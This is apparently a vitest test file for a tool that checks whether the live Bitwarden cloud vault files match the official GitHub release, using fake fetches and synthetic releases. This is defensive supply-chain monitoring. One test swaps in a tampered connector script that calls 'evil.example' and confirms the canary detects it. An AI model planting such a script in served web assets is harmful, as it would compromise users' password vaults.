/**
 * The cloud canary (tools/cloud-canary.ts) without network: its parsers, the check of live files
 * against a cloud core built from the synthetic Bitwarden release of the builders' tests, and one
 * run against a fake fetch that serves that release, its configs and two cloud vaults derived
 * from it.
 */

import {describe, expect, it} from 'vitest';
import {createCoreBuilder} from '@intactwarden/builders/coreBuilder.ts';
import type {CoreManifest} from '@intactwarden/core/schema/manifest.ts';
import {
  BASE,
  bitwardenRequest,
  buildReleaseZip,
  CLOUD,
  COMMERCIAL_ASSET,
  COMMIT,
  CONFIGS,
  EUPRD,
  releaseFiles,
  sha256,
  TAG,
  VERSION,
} from '../packages/builders/test/helpers/bitwardenFixture.ts';
import {
  deriveCloudFiles,
  type CloudDeployment,
} from '../packages/builders/test/helpers/cloudFiles.ts';
import {
  checkFiles,
  gitObject,
  linkedPaths,
  parseVersion,
  releaseAsset,
  runCanary,
} from './cloud-canary.ts';

const enc = (s: string): Uint8Array => new TextEncoder().encode(s);
const PLAN = {tag: TAG, assetName: COMMERCIAL_ASSET};
const DIGEST = 'ab'.repeat(32);
const ZIP = buildReleaseZip();

/** The release's files by core path ("/index.html"). */
const FILES = new Map(
  [...releaseFiles()].map(([name, data]) => [
    `/${name}`,
    typeof data === 'string' ? enc(data) : data,
  ]),
);

const US: CloudDeployment = {
  cacheTag: 'uscache1',
  mainName: 'app/main.1111111111aaaaaaaaaa.js',
  duoJsName: 'connectors/duo-redirect.2222222222aaaaaaaaaa.js',
  webauthnFbJsName: 'connectors/webauthn-fallback.3333333333aaaaaaaaaa.js',
};
const EU: CloudDeployment = {
  cacheTag: 'eucache1',
  mainName: 'app/main.1111111111bbbbbbbbbb.js',
  duoJsName: 'connectors/duo-redirect.2222222222bbbbbbbbbb.js',
  webauthnFbJsName: 'connectors/webauthn-fallback.3333333333bbbbbbbbbb.js',
};

/** What a cloud vault serves, by path: the release's files with the six derived ones. */
function vaultFiles(env: 'cloud' | 'euprd', to: CloudDeployment): Map<string, Uint8Array> {
  const files = new Map(FILES);
  const configs = {
    base: CONFIGS[BASE]!,
    env: CONFIGS[env === 'cloud' ? CLOUD : EUPRD]!,
    envName: env,
  };
  for (const d of deriveCloudFiles(FILES, configs, to)) files.set(d.path, d.bytes);
  files.set('/', files.get('/index.html')!);
  return files;
}

async function cloudCore(): Promise<CoreManifest> {
  return (await createCoreBuilder().build(bitwardenRequest(ZIP, 'cloud-us'))).core;
}

describe('the cloud canary', () => {
  it('reads the version of /version.json', () => {
    expect(parseVersion(enc('{ "version": "2026.11.0" }'))).toBe('2026.11.0');
    for (const bad of ['{"version":"2026.11"}', '{"version":1}', '[]', 'x', '{"version":"../1"}']) {
      expect(() => parseVersion(enc(bad)), bad).toThrow(/version/);
    }
  });

  it("takes the release's one asset of the plan's name with GitHub's digest", () => {
    const asset = {id: 7, name: COMMERCIAL_ASSET, size: 10, digest: `sha256:${DIGEST}`};
    const release = (over: Record<string, unknown> = {}) => ({
      tag_name: TAG,
      draft: false,
      assets: [{id: 1, name: 'other.zip', size: 1, digest: `sha256:${DIGEST}`}, asset],
      ...over,
    });
    expect(releaseAsset(release(), PLAN)).toEqual({id: 7, size: 10, sha256: DIGEST});
    expect(() => releaseAsset(release({draft: true}), PLAN)).toThrow(/no published release/);
    expect(() => releaseAsset(release({tag_name: 'web-v1.0.0'}), PLAN)).toThrow(/no published/);
    expect(() => releaseAsset(release({assets: [asset, asset]}), PLAN)).toThrow(/single asset/);
    expect(() => releaseAsset(release({assets: [{...asset, digest: null}]}), PLAN)).toThrow(
      /sha256/,
    );
    expect(() => releaseAsset(release({assets: [{...asset, size: 0}]}), PLAN)).toThrow(/size/);
  });

  it('reads the object a ref or tag points to', () => {
    expect(gitObject({object: {type: 'commit', sha: COMMIT}})).toEqual({
      type: 'commit',
      sha: COMMIT,
    });
    expect(() => gitObject({object: {type: 'commit', sha: 'HEAD'}})).toThrow(/git object/);
    expect(() => gitObject({})).toThrow(/git object/);
  });

  it('lists the same-origin files a document loads', () => {
    const html = enc(
      '<base href="/"><link rel="icon" href="images/favicon.png"><a href="#top">x</a>' +
        '<link href="https://fonts.example.org/f.css"><script src="app/main.0123.js"></script>' +
        '<img src="data:image/png;base64,AAAA"><script src="/connectors/x.js"></script>' +
        '<link href="app/main.0123.js">',
    );
    expect(linkedPaths(html, 'https://vault.bitwarden.com/')).toEqual([
      '/app/main.0123.js',
      '/connectors/x.js',
      '/images/favicon.png',
    ]);
    // Relative to the document's own directory, and never the document itself.
    expect(
      linkedPaths(enc('<img src="logo.svg"><a href="page.html">'), 'https://v.example/d/page.html'),
    ).toEqual(['/d/logo.svg']);
  });

  it('checks templated files by matchTemplate and exact files by sha256', async () => {
    const core = await cloudCore();
    const live = vaultFiles('cloud', US);
    const files = new Map(
      [
        '/index.html',
        `/${US.mainName}`,
        '/duo-redirect-connector.html',
        `/${US.duoJsName}`,
        '/version.json',
      ].map(p => [p, live.get(p)!]),
    );
    expect(await checkFiles(core, files)).toEqual([]);

    const main = live.get(`/${US.mainName}`)!.slice();
    const middle = main.length >> 1;
    main[middle] = main[middle]! ^ 1;
    const problems = await checkFiles(
      core,
      new Map([
        [`/${US.mainName}`, main],
        ['/version.json', enc('{"version":"2026.10.2"}')],
        ['/new.js', enc('x')],
      ]),
    );
    expect(problems).toHaveLength(3);
    expect(problems[0]).toMatch(
      /^\/app\/main\.1111111111aaaaaaaaaa\.js: does not match \/app\/main\.\{MAIN\}\.js/,
    );
    expect(problems[1]).toMatch(
      /^\/version\.json: sha256 [0-9a-f]{64}, the release has [0-9a-f]{64}$/,
    );
    expect(problems[2]).toBe('/new.js: not in the release');
  });
});

describe('a canary run', () => {
  const REPO = 'https://api.github.com/repositories/53538899';
  const RAW = `https://raw.githubusercontent.com/bitwarden/clients/${COMMIT}/`;
  const COM = 'https://vault.bitwarden.com';
  const EUR = 'https://vault.bitwarden.eu';

  /**
   * A fake fetch serving the release on GitHub and the two vaults, with `over` (URL → body)
   * replacing what they serve; records each request.
   */
  function world(over: Record<string, Uint8Array> = {}) {
    const urls = new Map<string, Uint8Array | object>([
      [
        `${REPO}/releases/tags/${TAG}`,
        {
          tag_name: TAG,
          draft: false,
          assets: [
            {id: 9, name: COMMERCIAL_ASSET, size: ZIP.length, digest: `sha256:${sha256(ZIP)}`},
          ],
        },
      ],
      [`${REPO}/git/ref/tags/${TAG}`, {object: {type: 'commit', sha: COMMIT}}],
      [`${REPO}/releases/assets/9`, ZIP],
      ...Object.entries(CONFIGS).map(([path, bytes]) => [`${RAW}${path}`, bytes] as const),
      ...[...vaultFiles('cloud', US)].map(([p, b]) => [`${COM}${p}`, b] as const),
      ...[...vaultFiles('euprd', EU)].map(([p, b]) => [`${EUR}${p}`, b] as const),
      ...Object.entries(over),
    ]);
    const requests: {url: string; auth: string | null}[] = [];
    const fetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = String(input);
      requests.push({url, auth: new Headers(init?.headers).get('authorization')});
      const body = urls.get(url);
      if (body === undefined) return new Response('not found', {status: 404});
      return body instanceof Uint8Array ? new Response(new Uint8Array(body)) : Response.json(body);
    }) as typeof globalThis.fetch;
    const out: string[] = [];
    const err: string[] = [];
    const run = () =>
      runCanary({
        fetch,
        token: 'tkn',
        stdout: t => void out.push(t),
        stderr: t => void err.push(t),
      });
    return {run, requests, out, err};
  }

  it('passes when both vaults serve what the release derives, with one download', async () => {
    const w = world();
    expect(await w.run()).toBe(0);
    expect(w.err).toEqual([]);
    expect(w.out).toEqual([
      `${COM}: ${VERSION}, 11 of 11 files match bitwarden-web@${VERSION}+cloud-us\n`,
      `${EUR}: ${VERSION}, 11 of 11 files match bitwarden-web@${VERSION}+cloud-eu\n`,
    ]);
    expect(w.requests.filter(r => r.url === `${REPO}/releases/assets/9`)).toHaveLength(1);
    // The token goes to the GitHub API only.
    for (const r of w.requests) {
      expect(r.auth, r.url).toBe(r.url.startsWith('https://api.github.com/') ? 'Bearer tkn' : null);
    }
  });

  it('fails, naming the file, when a live file does not match', async () => {
    const w = world({[`${EUR}/${EU.duoJsName}`]: enc('(()=>{fetch("https://evil.example")})();')});
    expect(await w.run()).toBe(1);
    expect(w.out[0]).toMatch(/^https:\/\/vault\.bitwarden\.com: .*11 of 11 files match/);
    expect(w.err).toEqual([
      expect.stringMatching(
        /^https:\/\/vault\.bitwarden\.eu: \/connectors\/duo-redirect\.2222222222bbbbbbbbbb\.js: does not match/,
      ),
    ]);
  });

  it('fails with the refusal when the builders refuse the release', async () => {
    const w = world({[`${RAW}${BASE}`]: enc('not json')});
    expect(await w.run()).toBe(1);
    expect(w.err).toEqual([
      expect.stringMatching(
        /^https:\/\/vault\.bitwarden\.com: the builders refuse web-v2026\.10\.1 for cloud-us \(derivation-failed\): /,
      ),
      expect.stringMatching(
        /^https:\/\/vault\.bitwarden\.eu: the builders refuse .* for cloud-eu /,
      ),
    ]);
  });

  it('fails when a vault names a release GitHub does not have', async () => {
    const w = world({[`${EUR}/version.json`]: enc('{"version":"2026.10.2"}')});
    expect(await w.run()).toBe(1);
    expect(w.err).toEqual([`${EUR}: GET ${REPO}/releases/tags/web-v2026.10.2: HTTP 404\n`]);
  });
});
